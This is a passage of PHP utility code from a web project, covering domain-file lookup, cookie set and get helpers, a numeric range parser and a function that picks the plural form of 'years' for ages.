		$domainsDir = $conf['domains'];
	}
	$domainsDir = OR_SYS_DIR . OR_DIRECTORY_SEPARATOR . $domainsDir;
	if (!is_dir($domainsDir)) { return false; }
	$dSep = '+&+';
	//$clientData = onrGetContent($clientFile);
	$files = onrFilesList($domainsDir, 'json'); 
	if (empty($files) || !is_array($files)) { return false; }
	if (isset($files[0]) && isset($files[0]['error'])) { return false; }
	$a = array();
	$find = array();
	$find['order'] = array();
	$find['domain'] = false;
	$find['file'] = array();
	$orders = array();
	foreach($files as $i => $f) {
	    if (isset($f['id']) && isset($f['path']) && !empty($f['id'])) {
	        $id = onrCryptName($f['id'], true);
	        $a = explode($dSep, $id);
	        $d = false;
	        $o = false;
	        if (isset($a[0])) { $d = $a[0]; }
	        if (isset($a[1])) { $o = $a[1]; }
	        if ($d == $domain) { 
	           	$find['file'][$o] = $f;
	            $find['order'][] = $o;
	            $find['domain'] = $d;
	        }
	    }
	}
	unset($files);
	if (onrEmpty($find)) { return false; }
	return $find;
}// onrFindDomain


/* Cookies */


function setMyCookies($key='', $data='') {
	if (onrEmpty($key, true) || !onrIsString($key)) { return false; }
	$url = onrUrl();
	if (isset($_COOKIE[$key])) {
		if (!$data) {
			setcookie($key, '', time() - 1000, '/', $url['name'], 0);
			setcookie($key, null, time() - 10000);
			unset($_COOKIE[$key]);
			return false; 
		}
		$_COOKIE[$key] = $data;
	}
	if (is_array($data)) { $data = serialize($data); } 
	setcookie($key, $data, time() + (1000 * 60 * 60 * 24 * 30), '/', $url['name'], 0);
	return $_COOKIE;
}// setMyCookies



function getMyCookies($key='', $type=false) {
	$res = array();
	if (!onrIsString($key) || onrEmpty($key, true)) { return $res; }
	if (isset($_COOKIE[$key])) {
		if ($type == 'array') {
			if (is_array($_COOKIE[$key])) {
				$res = $_COOKIE[$key];
			} else {
				$res = unserialize($_COOKIE[$key], ["allowed_classes" => false]);
			}
			return $res;
		}
		$res = $_COOKIE[$key];
	}
	return $res;
}// getMyCookies



function onrIsRange($str='', $dlm='', $notnull=false) {
	if (onrEmpty($str) || !is_string($str)) { return null; }
	if (onrEmpty($dlm) || !is_string($dlm)) { $dlm = ' - '; }
	$a = onrToArray($str, $dlm);
	if (!empty($a) && isset($a[0]) && isset($a[1])) {
		if ($notnull) {
			if ((int)$a[0] > 0 && (int)$a[1] > 0) { return array((int)$a[0], (int)$a[1]); }
		} else {
			if ((int)$a[1] > 0) { return array((int)$a[0], (int)$a[1]); }
		}
	}
	return null;
}// onrIsRange



function onrYearsAge($n=0) {
	$n = (int)$n;
	$n = abs($n) % 100;
    $n1 = $n % 10;
    if ($n > 10 && $n < 20) return onrTranslate('age years');
    if ($n1 > 1 && $n1 < 5) return onrTranslate('age years a');
    if ($n1 == 1) return onrTranslate('age year');
    return onrTranslate('age years');
}// onrYearsAge
?>